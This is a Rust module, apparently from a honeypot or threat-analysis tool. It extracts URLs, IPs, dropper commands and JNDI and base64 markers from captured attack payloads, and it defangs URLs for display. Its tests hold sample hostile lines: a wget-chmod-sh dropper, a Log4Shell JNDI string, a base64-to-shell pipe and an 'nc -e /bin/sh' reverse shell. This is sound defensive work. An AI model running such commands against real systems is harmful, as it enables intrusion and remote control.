//! What a payload contains (spec 11 §5): URLs, IPv4 addresses, dropper commands (`wget`, `curl`,
//! `tftp`, `busybox`, `chmod`, `sh`), and markers such as `${jndi:`. Payloads are searched as sent
//! and once percent-decoded. URLs and host names are returned **defanged** by [`defang`] when
//! shown; nothing found here is ever fetched or resolved (spec 10 §5, D-028).

use std::collections::BTreeSet;
use std::net::Ipv4Addr;

use serde::Serialize;

use crate::text;

/// The most bytes searched.
pub const MAX_INPUT: usize = 256 << 10;
/// The most items of each kind returned.
pub const MAX_ITEMS: usize = 32;
/// The longest item kept (longer ones are cut).
pub const MAX_ITEM: usize = 512;
/// The most candidates of each kind examined per view (repeats count), so no payload makes a
/// search long.
pub const MAX_CANDIDATES: usize = 4096;

/// What a payload contains.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize)]
pub struct Found {
    /// URLs, as sent (defang before showing).
    pub urls: Vec<String>,
    /// IPv4 addresses written out in the payload.
    pub addresses: Vec<Ipv4Addr>,
    /// Shell commands, from the command name to the end of the command.
    pub commands: Vec<String>,
    /// Markers: `jndi`, `base64`, `percent-encoded`.
    pub markers: Vec<&'static str>,
}

/// Searches `payload`.
pub fn find(payload: &[u8]) -> Found {
    let payload = payload
        .get(..payload.len().min(MAX_INPUT))
        .unwrap_or(payload);
    let mut urls = BTreeSet::new();
    let mut addresses = BTreeSet::new();
    let mut commands = BTreeSet::new();
    let mut markers = BTreeSet::new();
    let decoded = percent_decode(payload);
    let mut views: Vec<&[u8]> = vec![payload];
    if let Some(d) = &decoded {
        markers.insert("percent-encoded");
        views.push(d);
    }
    for view in views {
        find_urls(view, &mut urls);
        find_addresses(view, &mut addresses);
        find_commands(view, &mut commands);
        let lower = view.to_ascii_lowercase();
        if contains(&lower, b"${jndi:")
            || contains(&lower, b"jndi:ldap")
            || contains(&lower, b"jndi:rmi")
        {
            markers.insert("jndi");
        }
        if contains(&lower, b"base64 -d")
            || contains(&lower, b"base64 --decode")
            || contains(&lower, b"frombase64string")
        {
            markers.insert("base64");
        }
    }
    Found {
        urls: urls.into_iter().take(MAX_ITEMS).collect(),
        addresses: addresses.into_iter().take(MAX_ITEMS).collect(),
        commands: commands.into_iter().take(MAX_ITEMS).collect(),
        markers: markers.into_iter().collect(),
    }
}

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack.windows(needle.len()).any(|w| w == needle)
}

/// The payload with `%XX` sequences decoded, if it has any.
fn percent_decode(bytes: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(bytes.len());
    let mut changed = false;
    let mut rest = bytes;
    while let Some((&c, after)) = rest.split_first() {
        if c == b'%'
            && let Some([h, l]) = after.get(..2)
            && let (Some(h), Some(l)) = (hex_value(*h), hex_value(*l))
        {
            out.push((h << 4) | l);
            changed = true;
            rest = after.get(2..).unwrap_or_default();
            continue;
        }
        out.push(c);
        rest = after;
    }
    changed.then_some(out)
}

fn hex_value(c: u8) -> Option<u8> {
    char::from(c)
        .to_digit(16)
        .and_then(|d| u8::try_from(d).ok())
}

/// Bytes a URL or command can't contain (they end it).
fn ends_url(c: u8) -> bool {
    c.is_ascii_whitespace()
        || c.is_ascii_control()
        || !c.is_ascii()
        || b"\"'<>`|;{}\\^".contains(&c)
}

fn cut(bytes: &[u8]) -> String {
    text(bytes.get(..bytes.len().min(MAX_ITEM)).unwrap_or(bytes))
}

fn find_urls(view: &[u8], out: &mut BTreeSet<String>) {
    const SCHEMES: [&[u8]; 4] = [b"http://", b"https://", b"ftp://", b"tftp://"];
    let lower = view.to_ascii_lowercase();
    // Each scheme's next occurrence at or after `at`, searched again only once `at` passes it, so
    // the payload is scanned once per scheme (a rescan per URL is quadratic).
    let find_from = |scheme: &[u8], from: usize| {
        lower
            .get(from..)
            .and_then(|rest| rest.windows(scheme.len()).position(|w| w == scheme))
            .and_then(|i| i.checked_add(from))
    };
    let mut next: [Option<usize>; 4] = SCHEMES.map(|s| find_from(s, 0));
    let mut at = 0usize;
    for _ in 0..MAX_CANDIDATES {
        if out.len() >= MAX_ITEMS {
            break;
        }
        for (slot, scheme) in next.iter_mut().zip(SCHEMES) {
            if slot.is_some_and(|p| p < at) {
                *slot = find_from(scheme, at);
            }
        }
        let Some(start) = next.iter().flatten().copied().min() else {
            break;
        };
        let tail = view.get(start..).unwrap_or_default();
        let length = tail.iter().position(|&c| ends_url(c)).unwrap_or(tail.len());
        let url = tail.get(..length).unwrap_or_default();
        // A scheme with no host isn't a URL.
        let host_start = url
            .windows(3)
            .position(|w| w == b"://")
            .map_or(0, |i| i.saturating_add(3));
        if url.len() > host_start {
            out.insert(cut(url));
        }
        at = start.saturating_add(length.max(1));
    }
}

fn find_addresses(view: &[u8], out: &mut BTreeSet<Ipv4Addr>) {
    let mut i = 0usize;
    while i < view.len() && out.len() < MAX_ITEMS {
        let before_ok = i == 0
            || view
                .get(i.saturating_sub(1))
                .is_some_and(|c| !c.is_ascii_digit() && *c != b'.');
        let Some(&first) = view.get(i) else {
            break;
        };
        if !(before_ok && first.is_ascii_digit()) {
            i = i.saturating_add(1);
            continue;
        }
        let tail = view.get(i..).unwrap_or_default();
        let length = tail
            .iter()
            .position(|c| !(c.is_ascii_digit() || *c == b'.'))
            .unwrap_or(tail.len());
        let candidate = tail.get(..length).unwrap_or_default();
        let candidate = candidate.strip_suffix(b".").unwrap_or(candidate);
        if let Ok(s) = std::str::from_utf8(candidate)
            && let Ok(address) = s.parse::<Ipv4Addr>()
            && !address.is_unspecified()
        {
            out.insert(address);
        }
        i = i.saturating_add(length.max(1));
    }
}

fn find_commands(view: &[u8], out: &mut BTreeSet<String>) {
    const COMMANDS: &[&[u8]] = &[
        b"wget ",
        b"curl ",
        b"tftp ",
        b"busybox ",
        b"chmod ",
        b"sh -c",
        b"bash -c",
        b"/bin/sh",
        b"/bin/bash",
        b"nc ",
        b"ftpget ",
        b"perl -e",
        b"python -c",
        b"powershell",
    ];
    let lower = view.to_ascii_lowercase();
    for command in COMMANDS {
        let mut at = 0usize;
        for _ in 0..MAX_CANDIDATES {
            if out.len() >= MAX_ITEMS {
                break;
            }
            let Some(rest) = lower.get(at..) else {
                break;
            };
            let Some(offset) = rest.windows(command.len()).position(|w| w == *command) else {
                break;
            };
            let start = at.saturating_add(offset);
            // The word must start here (not `xwget`).
            let starts_word = start == 0
                || lower
                    .get(start.saturating_sub(1))
                    .is_some_and(|c| !c.is_ascii_alphanumeric() && *c != b'_' && *c != b'-');
            let tail = view.get(start..).unwrap_or_default();
            let length = tail
                .iter()
                .position(|&c| {
                    matches!(c, b';' | b'|' | b'&' | b'\n' | b'\r' | b'`' | 0)
                        || c == b'"'
                        || c == b'\''
                })
                .unwrap_or(tail.len());
            if starts_word {
                let line = tail.get(..length).unwrap_or_default().trim_ascii_end();
                out.insert(cut(line));
            }
            at = start.saturating_add(length.max(1));
        }
    }
}

/// A URL or host name made safe to show: `hxxp://`, `hxxps://`, `fxp://`, and dots in the host
/// written `[.]`, so it can't be followed by a click or by software that links URLs.
pub fn defang(url: &str) -> String {
    let lower = url.to_ascii_lowercase();
    let (scheme, rest) = match lower.find("://") {
        Some(i) => (
            lower.get(..i).unwrap_or_default(),
            url.get(i.saturating_add(3)..).unwrap_or_default(),
        ),
        None => ("", url),
    };
    let scheme = match scheme {
        "http" => "hxxp",
        "https" => "hxxps",
        "ftp" => "fxp",
        "tftp" => "tfxp",
        other => other,
    };
    let host_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let (host, path) = rest.split_at(host_end);
    let host = host.replace('.', "[.]");
    if scheme.is_empty() {
        format!("{host}{path}")
    } else {
        format!("{scheme}[://]{host}{path}")
    }
}

#[cfg(test)]
mod tests {
    #![allow(
        clippy::unwrap_used,
        clippy::indexing_slicing,
        clippy::arithmetic_side_effects
    )]

    use super::*;

    #[test]
    fn a_dropper_in_a_query() {
        let payload = b"GET /cgi-bin/;cd${IFS}/tmp;wget${IFS}http://203.0.113.9/x.sh;chmod 777 x.sh;sh x.sh HTTP/1.1\r\n\
            POST /boaform/admin/formLogin?cmd=busybox%20wget%20http%3A%2F%2F198.51.100.2%2Fmips";
        let f = find(payload);
        assert!(
            f.urls.contains(&"http://203.0.113.9/x.sh".to_owned()),
            "{f:?}"
        );
        assert!(
            f.urls.contains(&"http://198.51.100.2/mips".to_owned()),
            "{f:?}"
        );
        assert!(f.addresses.contains(&"203.0.113.9".parse().unwrap()));
        assert!(
            f.commands.contains(&"chmod 777 x.sh".to_owned()),
            "{:?}",
            f.commands
        );
        assert!(
            f.commands
                .contains(&"busybox wget http://198.51.100.2/mips".to_owned()),
            "{:?}",
            f.commands
        );
        assert!(f.markers.contains(&"percent-encoded"));
    }

    #[test]
    fn jndi_and_base64_markers() {
        let f = find(b"User-Agent: ${jndi:ldap://198.51.100.3:1389/a}");
        assert_eq!(f.markers, ["jndi"]);
        let f = find(b"echo d2dldA== | base64 -d | sh");
        assert!(f.markers.contains(&"base64"));
    }

    #[test]
    fn addresses_are_whole() {
        let f = find(b"v1.2.3.4.5 and 10.0.0.256 and 192.0.2.1. and 1.2.3");
        assert_eq!(f.addresses, ["192.0.2.1".parse::<Ipv4Addr>().unwrap()]);
    }

    #[test]
    fn commands_start_a_word() {
        let f = find(b"xwget http://a/b; nc -e /bin/sh 192.0.2.1 4444");
        assert!(
            !f.commands.iter().any(|c| c.starts_with("wget")),
            "{:?}",
            f.commands
        );
        assert!(
            f.commands
                .contains(&"nc -e /bin/sh 192.0.2.1 4444".to_owned())
        );
        assert!(f.commands.contains(&"/bin/sh 192.0.2.1 4444".to_owned()));
    }

    #[test]
    fn items_are_bounded() {
        let mut payload = Vec::new();
        for i in 0..100 {
            payload.extend_from_slice(format!("http://h{i}.example/ ").as_bytes());
        }
        payload.extend_from_slice(b"http://");
        payload.extend(std::iter::repeat_n(b'a', 2000));
        let f = find(&payload);
        assert_eq!(f.urls.len(), MAX_ITEMS);
        assert!(f.urls.iter().all(|u| u.len() <= MAX_ITEM));
    }

    #[test]
    fn repeats_cost_one_pass() {
        // Once quadratic: 270 KB of one repeated URL took 33 seconds.
        for input in [
            b"http://a ".repeat(30_000),
            b"xwget ".repeat(50_000),
            b"%41".repeat(90_000),
        ] {
            let t = std::time::Instant::now();
            let _ = find(&input);
            assert!(t.elapsed().as_secs() < 5, "{:?}", t.elapsed());
        }
    }

    #[test]
    fn defanging() {
        assert_eq!(
            defang("http://203.0.113.9/x.sh"),
            "hxxp[://]203[.]0[.]113[.]9/x.sh"
        );
        assert_eq!(
            defang("HTTPS://evil.example?a.b"),
            "hxxps[://]evil[.]example?a.b"
        );
        assert_eq!(defang("tftp://a.b"), "tfxp[://]a[.]b");
        assert_eq!(defang("example.com"), "example[.]com");
    }

    proptest::proptest! {
        #[test]
        fn never_panics(bytes: Vec<u8>) {
            let f = find(&bytes);
            for url in &f.urls {
                let _ = defang(url);
            }
        }
    }
}
